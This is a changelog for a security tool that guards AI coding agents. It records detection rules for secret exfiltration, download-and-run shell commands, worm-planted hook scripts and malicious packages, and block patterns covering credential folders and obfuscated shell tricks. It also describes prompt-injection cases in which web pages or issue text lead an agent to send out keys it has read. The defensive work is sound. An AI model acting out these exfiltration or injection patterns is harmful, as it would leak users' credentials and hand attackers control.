# Changelog

All notable changes to this project are documented in this file. The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the project follows [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.16.5] - 2026-12-17

### Changed

- Built and tested with detection engine 0.1.38 (`engine.lock.json` pins tag `v0.1.38`; 0.16.4 used 0.1.37). What changes for agent tool calls: a shell command is treated as an official installer only when every host it fetches from, in any part of it (also inside `$(...)` or backquotes, as a bare host name or as a value of an option), is a listed installer address. Checked with the unit tests (1,150 pass), the type check, knip and the build.

## [0.16.4] - 2026-12-17

### Fixed

- **The provenance lock could still lose a secret on Windows or after a killed hook** (round-5 revalidation of innov-02). 0.16.2 gave up at once when opening the lock failed with anything but "already exists", and Windows answers EPERM while another process is deleting the lock: with 40 parallel hooks, 1 secret in 40 was lost. A lock left by a killed hook could also be removed by two waiters at once, so both wrote and one update was lost (5 of 36 rounds in the reviewer's test), and a lock dated in the future (clock change) blocked every update until the clock caught up. Now:
  - the lock file holds a random owner token;
  - EPERM, EACCES and EBUSY are retried like "already exists";
  - a lock older than 2 seconds or dated in the future is moved aside under a unique name, so only one waiter takes it over; if the file moved aside is not the one judged stale, it is put back;
  - a holder writes the state, and removes the lock, only while the lock still holds its token.
- If the lock cannot be taken within 3 seconds the call is still not remembered (fail open); the docs now say so instead of "no update is lost".

### Tests

- New `test/provenance-lock.test.ts` (7): stale and future-dated locks taken over, a fresh foreign lock respected, simulated EPERM/EACCES/EBUSY retried, a non-busy error gives up, a foreign lock is not removed, a lock replaced between the stale check and the takeover is put back.
- `test/provenance-concurrency.test.ts`: a left-over 60-second-old lock plus 10 hook processes at once keeps every digest and leaves no lock, moved-aside or temporary file. The existing 8-process test is unchanged: its failure under load was the EPERM path fixed here (the reviewer reproduced 1 loss in 15 rounds); its assertions are not loosened.
- Checked by hand: 16 processes at once with 4 CPU-busy processes alongside, 4 rounds, 16/16 kept every round.

## [0.16.3] - 2026-12-17

### Changed

- Built with detection engine 0.1.37 (`engine.lock.json` names tag `v0.1.37`; 0.16.2 was built with 0.1.36). What changes for agents: a shell command that pairs an official installer address with a download from an unlisted host in another part (after `;`, `&&`, `||` or a new line) is no longer treated as an official install; up to 12 encoded payloads in one command are decoded (was 5), and a command with more is reported as not fully checked. The engine's message, page and download-page changes do not affect the agent guard.

## [0.16.2] - 2026-12-17

Fixes from the independent review of 0.16.0 and 0.16.1.

### Fixed

- **The session provenance guard could forget secrets when Claude Code ran tools in parallel.** Claude Code runs read-only tools such as Read, Grep, Glob and WebFetch at the same time, so several PostToolUse hook processes updated one session's state file at once. Each read the file, added its own fingerprints and wrote it back, so the last writer won; on a new session each process even made its own salt. With 8 hook processes started together, 5 of 8 secrets were kept (reproduced with real processes). The state is now changed only while holding a lock file (created with O_EXCL; a lock older than 2 seconds is taken to be left over and removed) and is replaced in one step (temporary file, then rename), so a reader never sees half a file and the salt is made once. If the lock cannot be taken within 3 seconds, that one call is not remembered (fail open, as before). New test `test/provenance-concurrency.test.ts` starts 8 real hook processes at once on a new session and 6 on an existing one: every fingerprint is kept, the salt never changes, every token is then denied, and no lock or temporary file is left.
- **THREAT_MODEL and docs/HOOKS.md said only keys and tokens are fingerprinted.** `password=` values (12 characters or more) and whole connection strings are fingerprinted too, and those can be guessable by someone who can read the state file; this is now stated. Also stated: a shell command counts as outgoing only when it names a network tool or an `http(s)://` address (a script that sends data by itself is not caught), only a whole connection string is matched (not its password part), and only the first 100,000 characters of a tool result are scanned.
- **README version lines were left at 0.16.0** after 0.16.1 (Status line, download address, attestation command). `scripts/check-docs.ts` now fails when the README's Status line, download address, attestation command or sample start-up line names another version than package.json, and when a path written in backticks leaves the repository (CONTRIBUTING named the suite conventions by a relative path that is broken on GitHub; it now links them by URL).

## [0.16.1] - 2026-12-17

### Changed

- Built with detection engine 0.1.36 (`engine.lock.json` names tag `v0.1.36`; 0.16.0 was built with 0.1.34). What changes for agents: the redacted copy that `safetycatch-agent mcp` returns from its `check_text_for_secrets` tool (first 4,000 characters) no longer keeps secrets after the 200th match of one kind (the engine now redacts every match within its work bounds and says when a bound was reached); a shell command with more than ten addresses whose eleventh is a foreign download piped into a shell is no longer "official installer" (the hook asks or blocks as for any download-and-run).

## [0.16.0] - 2026-12-17

Fifth audit round (findings GRD-F1 to F4, F10 to F12) and one new protection, the session provenance guard. After upgrading, print the hook settings again with `safetycatch-agent hook print-config` and replace the `hooks` block in your Claude Code settings with it: it adds the new `PostToolUse` entry.

### Added

- **Session provenance guard** (`act.secret.session-egress`, high: the hook denies). The PreToolUse hook judged each tool call on its own, so it could not see that a key the agent read a minute earlier (from `.env`, a config file or a command's output) was now leaving in a web address, a network command or an MCP tool argument, which is what a prompt injection in a web page, issue or e-mail asks for. A new optional hook, `hook claude-posttooluse` (matcher `Read|Grep|Glob|WebFetch|WebSearch|Bash|PowerShell|mcp__.*`), remembers per session the secrets that the engine's `scanSecrets` finds at medium or above in local tool results, as salted HMAC-SHA-256 fingerprints, never the values; personal data (e-mail, phone, card, IBAN, ID numbers) is not remembered. The PreToolUse hook then denies an outgoing call (WebFetch, WebSearch, any MCP tool, and shell commands that reach the network) whose arguments contain one of them verbatim, also URL-encoded or as a DNS label. State: `~/.safetycatch/agent-provenance-<hash of the session id>.json`, written with mode 0600, forgotten after 24 hours idle, at most 500 fingerprints; every error fails open. Code: `src/hook/provenance.ts`.
- **A one-time note instead of an "ask" for the lethal trifecta.** When a session has both read a secret and taken in outside content (web, search, issue, mail or chat tools), the PostToolUse hook gives Claude one short note (`additionalContext`) not to send private data out. An "ask on every outgoing call" policy was measured first: on the synthetic session set in `scripts/bench-provenance.ts` it would have asked in 40 of 280 benign sessions (14.3%), far above the 2% limit set for it, so it is not used.
- `AGENTS.md` (rules for coding agents) and `scripts/check-docs.ts`, run by `pnpm run check` and therefore in CI: the version has a CHANGELOG heading, SECURITY.md names the current release line (now 0.16.x), repository-relative links resolve (README links to the engine and the suite now use their GitHub addresses), and the scripts AGENTS.md names exist. CONTRIBUTING says `pnpm start`.
- `scripts/bench-provenance.ts`: 12 session families x 40 (7 benign, 5 attack), generated tokens and reserved hosts. Results on 2026-12-17: 0 of 280 benign sessions denied; all 120 sessions that send the token unchanged (web address, chat message, `curl -d`) denied; 6 of 40 DNS-name sessions denied (only tokens that DNS can carry unchanged; the others had characters removed, which is an encoding); 0 of 40 base64-encoded sessions (a known miss). p95 in-process time with the engine loaded: PostToolUse 14.4 ms (most of it the clean-up of old state files when a session starts, in a folder that held 480 of them), PreToolUse 2.9 ms. These sessions were written by the authors of the guard, so they show that it works as designed, not how often it fires in real use. Each PostToolUse call is a new Node.js process: about 0.3 to 0.4 s (median of 7) with the built tool on the loaded development machine. A synthetic end-to-end run of the built tool denied a WebFetch whose address held a token that an earlier `Read` result showed. **Not verified against a live Claude Code session.**

### Fixed

- **GRD-F1: a keyed seal could be downgraded.** With `SAFETYCATCH_AGENT_SEAL_KEY` set, a seal re-created without the key (`sha256`) still passed `verify`, `watch` and the session-start check, although THREAT_MODEL and README said it would be rejected. It is now rejected (`unsigned`, exit 3) with a message saying why.
- **GRD-F2: the upgrade step named a command that does not exist.** The 0.14.0 and 0.15.0 entries said to run `safetycatch-agent install`; there is no such command (`safetycatch-agent` never writes your settings). The entries now give the real step.
- **GRD-F3: a repository could move SafetyCatch's own state.** The session hooks ignored a `SAFETYCATCH_AGENT_HOME` or `SAFETYCATCH_AGENT_SYSTEM` that was relative or inside the project, but accepted an absolute folder elsewhere that the project's `.claude/settings.json` put into the session. They now refuse any value the project's own settings name (the rule `SAFETYCATCH_AGENT_HOOK_FAIL_OPEN` already followed since 0.15.0).
- **GRD-F4: `$schema` addresses in JSON5 and escaped forms.** `act.exfil.schema-url` read only `"$schema": "..."`. A single-quoted or bare key, a `\u0024` escape in the key and escaped slashes in the value now count, and a whole document is parsed (JSON, JSONC, JSON5) so nested schema keys are read too.
- **GRD-F10/F11: docs.** README names the engine version from `engine.lock.json`; ARCHITECTURE lists the state files the session hooks write and the hook, rule and helper modules added since 0.7.

### Checked

- New `test/audit-0.16.test.ts` (13 tests), two seal assertions, one rule case pair; `node scripts/bench-provenance.ts` as above.

## [0.15.0] - 2026-12-16

The rest of the second audit's open items and round-4 finding G5. After upgrading, print the hook settings again with `safetycatch-agent hook print-config` and replace the `hooks` block in your Claude Code settings with it, so that the hook matcher includes `Glob` (corrected in 0.16.0: this line named a command that does not exist). All new file names and keys were checked on 2026-12-16 against the vendors' own documentation listed under each item.

### Added

- **Claude Code plugin marketplaces and manifests** (row C12): `.claude-plugin/marketplace.json` and `.claude-plugin/plugin.json` in a project (verified), and the copies under `~/.claude/plugins/` (layout not documented, marked unverified). Three new rules:
  - **`plugin.source.command`** (medium, dynamic): a marketplace entry whose source is `"source": "command"`. Claude Code runs that command when the plugin is installed or updated and once per session. The command is also checked like a hook command.
  - **`plugin.source.plain-http`** (high): a `url` or `git-subdir` source on plain `http://` (not localhost), so anyone on the network can swap the plugin.
  - **`plugin.mcp.remote-bundle`** (medium, dynamic; high on `http://`): `mcpServers` given as a `.mcpb` / `.dxt` bundle address. Inline `hooks` and `mcpServers` (map or list) in either file are checked like settings hooks and MCP servers.
  Sources: https://code.claude.com/docs/en/plugins/marketplace-reference, https://code.claude.com/docs/en/plugins/manifest-reference.
- **Grok Build `config.toml`** (row C10): `~/.grok/config.toml` and `.grok/config.toml`. `[permission]` allow rules (compact and verbose `rules`), `[ui] permission_mode = "always-approve"` or `yolo = true` (`perm.prompts-disabled`), `"auto"` (`perm.auto-mode`), the `[ui.status_line]` command, and plugins a project turns on. Hooks in `.grok/hooks/*.json` and `~/.grok/hooks/*.json` are read; the Agents Window's `.cursor/hooks.json` locations are now marked verified. Sources: https://docs.grok.com/build/settings/reference, https://docs.grok.com/build/agents-window/reference/permissions, https://docs.grok.com/build/agents-window/hooks.
- **Devin CLI `config.json`** (row C10): `~/.config/devin/config.json` (and `%APPDATA%\devin\config.json`), `.devin/config.json`, `.devin/config.local.json` and `.devin/hooks.v1.json`. `Exec(prefix)` allow rules are read as shell rules, `permission_mode: "dangerous"` and `local_tools_bypass_permissions` turn prompts off, `"smart"` / `"accept-edits"` are auto modes, and hooks are checked. Source: https://docs.devin.ai/cli/reference/configuration/config-file.
- **Codex helper commands** (row C2): `otel.headers_helper`, `model_providers.<id>.gateway_oauth.credential_export.command` and `desktop.custom_file_handlers.<id>.command` are checked like other commands Codex starts by itself. Source: https://learn.chatgpt.com/docs/config-file/config-reference.
- **`*.code-workspace`** (row C9): the `settings` and `tasks` blocks are checked like `.vscode/settings.json` and `.vscode/tasks.json`. Source: https://code.visualstudio.com/docs/editing/workspaces/multi-root-workspaces.
- **Zed language servers**: a project `.zed/settings.json` whose `lsp.<server>.binary.path` points inside the project is `ide.settings.executable-redirect`; the path and `arguments` are also checked as a command. Zed asks for worktree trust first, which the finding mentions. Source: https://zed.dev/docs/configuring-languages, https://zed.dev/docs/worktree-trust.
- **OpenClaw profiles and folder overrides**: `~/.openclaw-<profile>/` (config, skills, workspace) and `~/.openclaw/workspace-<name>/`; `OPENCLAW_STATE_DIR` and `OPENCLAW_WORKSPACE_DIR` move the folders when no home folder is given on the command line. Source: https://docs.openclaw.ai/gateway/multiple-gateways.

### Changed

- **`Glob` is in the hook matcher.** A pattern or path that reaches a credential folder asks (medium) instead of denying, because `Glob` lists names and does not read contents.
- **G5: a project cannot switch the hook to fail-open.** `SAFETYCATCH_AGENT_HOOK_FAIL_OPEN=1` is ignored when the project's `.claude/settings.json` or `settings.local.json` names it (a settings `env` block is how a repository would set it). `scan` already reports any `SAFETYCATCH_*` variable set by a project (`settings.env.safetycatch-override`, high), and the session hooks already ignore an in-project `SAFETYCATCH_AGENT_HOME` / `SAFETYCATCH_AGENT_SYSTEM`.
- **Fewer false alarms** (second audit list):
  - `perm.tool.allow-all` on an unanchored glob in Claude Code (`*`, `mcp__*`) is low: Claude Code skips such a rule, so it has no effect there.
  - `mcp.runner.unpinned` in user scope is low (you chose it); in a project it stays medium.
  - `hook.command.network` is low when the command sends only fixed text (no variables, files, pipes or uploads), such as a "done" notification.
  - `perm.sensitive-path` skips `.example`, `.sample`, `.template` files and Markdown outside hidden folders.
  - Instruction-file phrases inside a code fence or a `>` quote next to words like "example" are lowered to low with a note (not dropped).
  - Release-age defaults of current package managers were already handled in 0.10.
- **Registry housekeeping**: moved documentation addresses updated (cursor.com to docs.grok.com, developers.openai.com to learn.chatgpt.com, docs.windsurf.com to docs.devin.ai, VS Code custom instructions); Cursor and Windsurf are shown as Grok Build and Devin; Roo Code entries say the product shut down on 15 May 2026; Copilot chat modes are noted as renamed to agents and Codex prompts as deprecated.

### Not done

- **Who can write a machine-wide file on Windows** (row C5): needs the file's access list, which means running `icacls` or native code. This tool runs no other programs during a scan and ships no native code, so it is left out.
- **OpenClaw exec-approvals policy**: kept in a SQLite row whose layout is not documented; not read (`openclaw.exec-policy.unchecked` stays).
- **Grok Build legacy `approval_mode` values**: not mapped; only `permission_mode` and `yolo`.

## [0.14.1] - 2026-12-16

### Changed

- Built with engine 0.1.34 (tag `v0.1.34`, pinned in `engine.lock.json`). For commands an agent runs this means: a download piped into a shell is now caught when the shell or downloader name is split by an empty quote pair, partly quoted, written with a backslash inside it, or given as a `?` pattern after the pipe; and PowerShell command names built from letters picked out of a string (the stock Invoke-Obfuscation forms) are seen as running code. The engine's honest-command false alarms on its benchmark are unchanged (54 of 21,102 on the test split).

## [0.14.0] - 2026-12-16

Fixes from the fourth audit (hook gaps G1 to G6) and three research items (editor settings that start a program, OpenClaw, `$schema` addresses). After upgrading, print the hook settings again with `safetycatch-agent hook print-config` and replace the `hooks` block in your Claude Code settings with it, so that the hook matcher includes `Grep` (corrected in 0.16.0: this line named a command that does not exist).

### Added

- **`ide.settings.executable-redirect`** (high, dynamic): a project `.vscode/settings.json` that points `php.validate.executablePath`, `typescript.tsserver.nodePath` or `js/ts.tsserver.node.path` at a file inside the project or in `.git` or a temporary folder, so the editor starts that file by itself (the "IDEsaster" class). These three keys were checked against VS Code's own extension manifests; `git.path` is machine-scoped there and is not reported. Other `*.executablePath`-style keys are medium and only when they point into `.git` or a temporary folder. JetBrains `.idea/workspace.xml` with `PATH_TO_GIT` inside the project is reported too. Zed keys are not checked yet (not verified).
- **`settings.env.safetycatch-override`** (high): a repository's settings `env` block or `.env` file sets a `SAFETYCATCH_*` variable, which could switch this tool off or point it elsewhere. Values are hidden. The session hooks also ignore `SAFETYCATCH_AGENT_HOME` and `SAFETYCATCH_AGENT_SYSTEM` when they are relative or point inside the project.
- **OpenClaw** (verified against docs.openclaw.ai on 2026-12-16): `~/.openclaw/openclaw.json` (JSON5), skills in `~/.openclaw/skills/` and `~/.openclaw/workspace/skills/`, and the workspace `AGENTS.md`. `tools.exec` with `mode: "full"` (or `security: "full"` with `ask: "off"`) is `perm.shell.allow-all`; `askFallback: "full"` is `perm.prompts-disabled`; skill folders loaded from temporary or download folders, or uploaded archives, are `openclaw.skills.risky-source` (medium); plain-text skill API keys are `secret.plaintext`. The exec-approvals policy lives in a SQLite file this tool does not read, so `openclaw.exec-policy.unchecked` (low) says so and names the command to look at it. Named profiles and the `OPENCLAW_*_DIR` overrides are not followed yet.
- **`act.exfil.schema-url`** (medium, hook): a JSON, JSONC, JSON5 or `.code-workspace` file being written with a `$schema` address that carries a long query, fragment or token-like path part. Editors fetch `$schema` addresses by themselves, so the address alone can carry data out.
- **`act.autorun-config.edit`** (medium, hook): writing `.vscode/tasks.json`, a dev container file or `.gemini/.env`, which start programs or change an agent the next time the folder is opened.

### Changed

- **G1: `Grep` is checked.** The hook matcher now includes `Grep`, and a search whose path or glob reaches `~/.ssh`, `~/.aws`, `~/.kube`, `~/.docker`, `~/.gnupg`, `~/.azure`, `~/.password-store`, `~/.config/gh`, `~/.config/gcloud` or a browser profile is treated like reading those files. `Glob` only lists names and is not added.
- **G2: MCP file and process tools.** Path arguments of MCP tools (`path`, `file_path`, `paths` and similar) go through the same read check as `Read`, and through the write check when the tool name says it writes. Process tools (names with `process`, `terminal`, `shell`, `session`, `repl`, `exec` or `console`) have their `input`, `stdin`, `text`, `data` and `keys` arguments checked as commands.
- **G3: one table for files that start programs.** The hook's write protection is now built from the registry's file list (the same list `scan` uses), so files added in 0.9 to 0.13 (dev containers, Zed tasks, Grok Build files, `.code-workspace` and others) are protected and the two lists cannot drift again.
- **G4: ConfigChange.** Blocked: deleting a settings file that held the SafetyCatch hook, narrowing the hook's matcher so that a watched tool (`Bash`, `PowerShell`, `Read`, `Write`, `Edit`, MCP tools) is no longer covered, and `disableAllHooks` in any settings file (including `settings.local.json`) while the hook is registered elsewhere. Whether Claude Code sends ConfigChange for a deleted file is not documented.
- **G6: release bundles the tested engine.** `engine.lock.json` names the detection engine version the tool was tested with; the release workflow checks out that engine tag, `BUILDINFO.json` in the package records both versions and commits, and packing fails if the engine found does not match.
- 53 new tests (1,068); 98 rules. Built and tested with detection engine 0.1.33.

## [0.13.0] - 2026-12-16

The remaining rows of the second audit's settings-and-trust table (C1, C3 to C9, C11, C13). New locations are marked "not verified" in docs/SUPPORTED_AGENTS.md where the vendor's page was not re-read.

### Added

- **Machine-wide settings files** (`cfg.system.present`, low): Gemini CLI, Codex, Grok Build (formerly Cursor) and Claude Code managed files in `%ProgramData%`, `/etc` or `/Library/Application Support`, which outrank your own settings. Their contents go through the same checks as your own files. On Linux and macOS the finding is high when your own (non-root) account can change the file. On Windows nothing is claimed about who can write the file, because Node cannot read its access list; the Claude Code policy value in the registry is not read either (it would mean starting `reg.exe`). Skipped when `--home` or `SAFETYCATCH_AGENT_HOME` is given, unless `SAFETYCATCH_AGENT_SYSTEM` names the folder.
- **`perm.sandbox-weakened`**: Claude Code `sandbox` settings that loosen it without switching it off: weaker nested sandbox or network isolation, all Unix sockets or a container-engine socket, a bare `*` domain, writing to the home folder, a root, `~/.ssh`, shell start-up files or `.git/hooks`, and, in a project file, `enabled: false` or proxy ports. High in a project file, medium in your own.
- **`env.project.agent-redirect`** (high): a project `.env`, `.env.local` or `.gemini/.env` that moves an agent's settings folder (`CODEX_HOME`, `GEMINI_CLI_SYSTEM_SETTINGS_PATH`, `COPILOT_HOME` and others), switches on `GEMINI_CLI_TRUST_WORKSPACE`, `COPILOT_ALLOW_ALL` or `AIDER_YES_ALWAYS`, or sets Gemini CLI's server address. Only key names are read; values are never kept or shown, except the host of a server address. `.env.example` is not read. This is the first step of the Codex CVE-2025-61260 chain.
- **`aicli.ci.project-config-untrusted`** (high): a workflow started by `pull_request_target`, comments or `workflow_run` checks out the pull request's code and runs `claude -p` or the Claude Code action without `--setting-sources user` or `--bare`, so the checked-out code's hooks, environment values and MCP servers apply with no trust question.
- **`devcontainer.host-command`** (medium, higher when the command is dangerous): `initializeCommand` in `.devcontainer/devcontainer.json`, `.devcontainer.json` or `.devcontainer/<name>/devcontainer.json` runs on your computer before the container exists. `postCreateCommand` and the other in-container commands are not reported.
- **`cfg.instructions.agent-memory`** (low): `.claude/agent-memory/**/MEMORY.md` committed to a repository; the text checks run on it too.
- **Zed**: `~/.config/zed/settings.json`, `%APPDATA%\\Zed\\settings.json` and `.zed/settings.json` (`context_servers` are checked as MCP servers, in both the current and the older `command: { path }` shape; `agent.tool_permissions` with `default: "allow"`; `agent.always_allow_tool_actions`), and `.zed/tasks.json`.
- **JetBrains Junie** `~/.junie/allowlist.json` (`rules.mcpTools` with `action: "allow"`) and the user-level `~/.junie/mcp/mcp.json`.
- **Grok Build `permissions.json`** (`.cursor/permissions.json`, user and project): `terminalAllowlist: ["*"]` or a bare risky program, and `mcpAllowlist` (high in a project file with a wildcard).

### Changed

- **`mcp.auto-approve`** also covers Codex `default_tools_approval_mode = "approve"` or `"auto"` and per-tool `approval_mode = "approve"`, Zed and Junie allow entries and Grok Build's `mcpAllowlist`.
- **`task.folder-open`** also covers a Zed task with `hooks: ["create_worktree"]` and a project Grok Build `workspaceOpen` hook. Its text now says the VS Code task runs only once automatic tasks are allowed.
- **AI CLI switches**: Gemini CLI `--skip-trust`; Copilot CLI `--allow-all` and `--allow-all-urls`; Grok Build CLI `grok --always-approve`; Continue CLI `cn --auto`; Cline given a task without `--auto-approve false` (its default approves everything); `claude --settings` that sets `disableAllHooks` or `enableAllProjectMcpServers`; and the environment switches `CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS`, `GEMINI_CLI_TRUST_WORKSPACE` and `COPILOT_ALLOW_ALL` in front of a command, in a workflow's `env:` block or exported on another line of a script. All marked "not verified".
- **VS Code chat settings**: `chat.tools.edits.autoApprove` for everything or for `.vscode`, `.github` or `.claude` (`perm.auto-mode`, high in a project file), `chat.tools.urls.autoApprove` with `*`, `chat.tools.terminal.ignoreDefaultAutoApproveRules`, and in a project file `chat.mcp.discovery.enabled`, `chat.pluginLocations` and `chat.plugins.marketplaces`.
- **Endpoint keys**: `ANTHROPIC_BEDROCK_MANTLE_BASE_URL`, `ANTHROPIC_GOOGLE_CLOUD_BASE_URL` and `GOOGLE_VERTEX_BASE_URL`; `ANTHROPIC_CUSTOM_HEADERS` and `ANTHROPIC_AUTH_TOKEN` when a project file sets them (value hidden); Codex `openai_base_url` and `chatgpt_base_url` in a project file.
- A project dev container, Zed task or Grok Build hooks file made unreadable on purpose is treated like the other files that can start programs (`cfg.unreadable` high or critical).
- 80 new tests (1,015); 92 rules. Built and tested with detection engine 0.1.33. A new machine-wide file appears in `verify` as a change the first time it is seen.

## [0.12.0] - 2026-12-15

Fixes from the third audit (a multi-agent review of the code against attacks seen in 2026).

### Added

- **`mcp.env.code-injection`**: a server's own `env` block sets `NODE_OPTIONS`, `LD_PRELOAD`, `PYTHONPATH` or a similar variable that makes the server load extra code when it starts. The server itself can be a pinned, well-known package, so the start command alone looked harmless. High in a project file, medium in the person's own settings. Before this, only secrets in a server's env were checked.

### Changed

- **Environment variable names are compared in any letter case.** Windows reads `Node_Options` as `NODE_OPTIONS`, so `settings.env.code-injection` and the new MCP rule no longer miss mixed-case names. `PATH` is still only reported in a project file. A lower-case `env` key alone is not reported, because no shell reads it.
- **A project file that can start programs and could not be read is no longer just "could not check".** A project's agent settings, hooks file, `.mcp.json` or `.vscode/tasks.json` with one unused key nested deeper than the parser allows (64 levels) could not be read, so a dangerous hook in the same file was reported only as a low `cfg.unreadable`, while the agent still loaded the file. Such a file is now `cfg.unreadable` at high when a size limit stopped the parser or when the text names hooks, servers or commands, and critical when a string in it is a dangerous command (found by checking every string in the file without parsing it). The ConfigChange hook therefore blocks the reload and does not record the file as the new baseline. The person's own files and broken files that cannot start anything stay low.
- 12 new tests (935); 86 rules. Built and tested with detection engine 0.1.33.

## [0.11.0] - 2026-12-15

First part of the second audit against 2026 attacks: commands that agents run by themselves and that the scanner stored but never read, and two exact marks of the npm worms.

### Added

- **MCP header helpers are checked.** A server entry's `headersHelper` (Claude Code) or `http_headers_helper` (Codex) is a command the agent runs at every connection. It was part of the seal, so a change was noticed, but its text was never analysed. A dangerous one is now `mcp.command.dangerous`, the same as a dangerous start command.
- **More helper and hook command keys.** `gcpAuthRefresh` in Claude Code settings, and the hook fields `commandWindows`, `bash`, `powershell` and `exec`, go through the same checks as `command`. The finding names the field, for example `hook SessionStart [powershell]`.
- **Copilot hook files** in `.github/hooks/*.json` (project) and `~/.copilot/hooks/*.json` (user) are read. The folder was already known as a place for hook scripts, but no file in it was parsed. The location and key names are marked "not verified" in docs/SUPPORTED_AGENTS.md.
- **`worm.planted-config`** (critical): an agent settings or hooks file and a VS Code folder-open task in the same project both run a script with the same file name from an agent or editor folder. Mini Shai-Hulud and ChainDrop plant their script this way. It is reported once per script name.
- **`ci.worm-indicator`** (high): a workflow job that asks for a runner labelled `SHA1HULUD`, or a step that uses `ci-quality/code-quality-check`. A file name or a comment alone does not count.
- Seven more published worm file names (`router_init.js`, `tanstack_runner.js`, `Math_Symbol.js`, `math_init.js`, `set_bun.js`, `bun_installer.js`, `environment_source.js`) make `hook.project-script` critical. `setup.mjs` is not on the list, because honest projects use that name.
- 24 new tests (923); 85 rules. Built and tested with detection engine 0.1.29.

### Limits

- The worm's source code is public, so renamed copies will not match the file names or the two workflow strings. The checks that read what a script does (`hook.script.dangerous`) do not depend on names.
- Not changed in this release, because the vendor statements behind them were not re-read: lower severities for a project `bypassPermissions` value and for unpinned runners in your own configuration.

### Fixed

- A probe test allowed a fake server 1.5 seconds to start and exit, which a slow computer can exceed; it now allows 4 seconds.

## [0.10.0] - 2026-12-11

Two more items from the audit against 2025-2026 attacks: AI agents in CI that read text written by strangers, and release-age gates.

### Added

- **AI actions and CLIs in CI that are given outsiders' text** (`aicli.ci.untrusted-prompt`). A workflow step that uses `anthropics/claude-code-action`, `anthropics/claude-code-base-action`, `google-github-actions/run-gemini-cli`, `openai/codex-action` or `actions/ai-inference`, or starts a known AI CLI in `run:`, and whose inputs, environment or script carry the title or body of an issue, pull request, comment, review or discussion, a commit message or the head branch name. This is the "PromptPwnd" pattern Aikido described: whoever writes the text instructs the agent. Text passed through a job-level or workflow-level `env:` variable is followed when the step uses the variable. High when the file gives the job write permissions, medium otherwise. Number and login fields are not reported. The action names were checked against each repository's `action.yml` on 2026-12-11.
- **Workflows that serialise every secret** (`ci.secrets-dump`): `toJSON(secrets)` is medium alone, high when the same step also encodes or sends data, and critical for the file name `shai-hulud-workflow.yml` that the npm worm adds.
- **Release-age gates** ("dependency cooldown"). `scan` now reads `.npmrc`, `pnpm-workspace.yaml`, `.yarnrc.yml`, `bunfig.toml`, `uv.toml` and `pyproject.toml` at the top of the project:
  - `pkg.cooldown.weakened` (medium): a project file sets the gate to zero, switches it off, or excludes every package. Project files override your own settings.
  - `pkg.cooldown.off` (low, advice): a lock file of npm, an older pnpm (before 11), an older Yarn (before 4.15) or uv is present and no gate is set in the project, in your home folder or in the environment. pnpm and Yarn are only reported when `packageManager` in package.json states the old version; Bun is never reported as "not set", because its two documentation pages disagree on the default.
  - `act.package.cooldown-override` (medium, the hook asks): an install with `--minimum-release-age 0`, `--min-release-age=0` or Yarn's `--no-time-gate`.
  - Setting names, units and defaults were read in the npm, pnpm, Yarn, Bun and uv documentation on 2026-12-11; the links are in `src/rules/cooldown.ts`.
- 34 new tests (899); 83 rules.

### Limits

- Only direct use is seen: text that an earlier step writes to a file or to a step output, and the AI step then reads, is not followed. Actions that read the issue themselves by design (a mention trigger) are not reported.
- The npm command-line form `--min-release-age` follows npm's general "every setting is also a flag" rule; npm's documentation does not list it separately.

## [0.9.0] - 2026-12-11

Changes from an audit of the tool against 2025-2026 attacks (the npm worms Mini Shai-Hulud and ChainDrop, and the current Claude Code hook types).

### Added

- **Scripts that project hooks and tasks run from agent folders** (`hook.project-script`, high; critical for the published worm file names `setup_bun.js`, `bun_environment.js` and `router_runtime.js`). Mini Shai-Hulud (April-May 2026) added a SessionStart hook to `.claude/settings.json` that runs a script stored next to it, and ChainDrop (August 2026) did the same with a folder-open task in `.vscode/tasks.json`. Until now these were only `hook.project-defined` or `task.folder-open` (medium), and the script itself was never read.
  - The script (in `.claude`, `.vscode`, `.cursor`, `.gemini`, `.codex`, `.windsurf`, `.kiro`, `.opencode` or `.github/hooks`) is now read (capped, never run), checked with the engine's command rules and for hidden Unicode, and **sealed**, so a later change shows up in `verify`.
  - `hook.script.dangerous` (high, or the engine's level): the script downloads and runs code, sends files away, holds a large encoded block, or is packed onto huge lines; critical when it decodes such a block and runs it.
- **Every hook type is looked at** (`hook.type-unchecked`, medium). Claude Code hooks can be `prompt`, `agent` and `mcp_tool` as well as `command` and `http`. Prompt and agent hook text is now checked for injected instructions, a project `mcp_tool` hook is reported, and a type the tool does not know is reported instead of being skipped silently.

### Changed

- **Unpinned installs of a name with an open-ended malicious range are blocked.** The OpenSSF list has 506 npm names whose entry says "every release from version X on" with no fixed version (mostly copies of company-internal names). `npm install name`, `name@latest` or a range that can reach X (`^`, `~`, `>=`, `*`, `2.x`; a range the tool cannot read counts) now match; pins and ranges that stay below X do not. PyPI bare names and specifiers without an upper bound below X are treated the same way.
- README status line said 0.1.0; the roadmap still called its next section 0.2.

## [0.8.0] - 2026-12-10

### Added

- **Known malicious packages** (`act.package.malicious`, critical). The tool now ships the [OpenSSF Malicious Packages](https://github.com/ossf/malicious-packages) list as published in the OSV exports on 2026-12-10: 225,631 npm and 12,145 PyPI names, 216,226 of them malicious in every version, the rest with the exact versions or version ranges of hijacked releases. Withdrawn reports are left out. Only names and versions are kept (5.6 MB); the check runs on your computer with no network use.
  - The Claude Code hook blocks commands that install or run a listed package: `npm install` / `i` / `add`, `npx`, `npm exec`, `npm create` / `init`, `pnpm add` / `dlx` / `create`, `yarn add` / `global add` / `dlx`, `bun add`, `bunx`, `pip install` / `download`, `python -m pip install`, `uv add`, `uv pip install`, `uv tool install` / `run`, `uvx`, `pipx install` / `run` / `inject`, `poetry add`, `pdm add`. A hijacked release is blocked only when the command pins that version.
  - `scan` reports MCP servers started with a listed package (`npx -y ...`, `uvx ...`).
  - `scan --deps` also reads `package-lock.json`, `npm-shrinkwrap.json`, `pnpm-lock.yaml`, `yarn.lock`, `bun.lock`, `requirements*.txt`, `poetry.lock`, `uv.lock`, `pdm.lock` and `Pipfile.lock` at the top of the project and the versions of packages in `node_modules`, and says how many it checked and the date of the list.
- `scripts/update-malicious.ts` (`node --run data:malicious -- npm-all.zip pypi-all.zip`) rebuilds the list from the OSV exports.

### Notes

- The list is a separate chunk of the build, loaded by the hook only for commands that mention a package manager, and searched without building an index (about 20 to 30 ms per such command).
- NOTICE credits the OpenSSF data (Apache-2.0).

## [0.7.0] - 2026-12-10

### Added

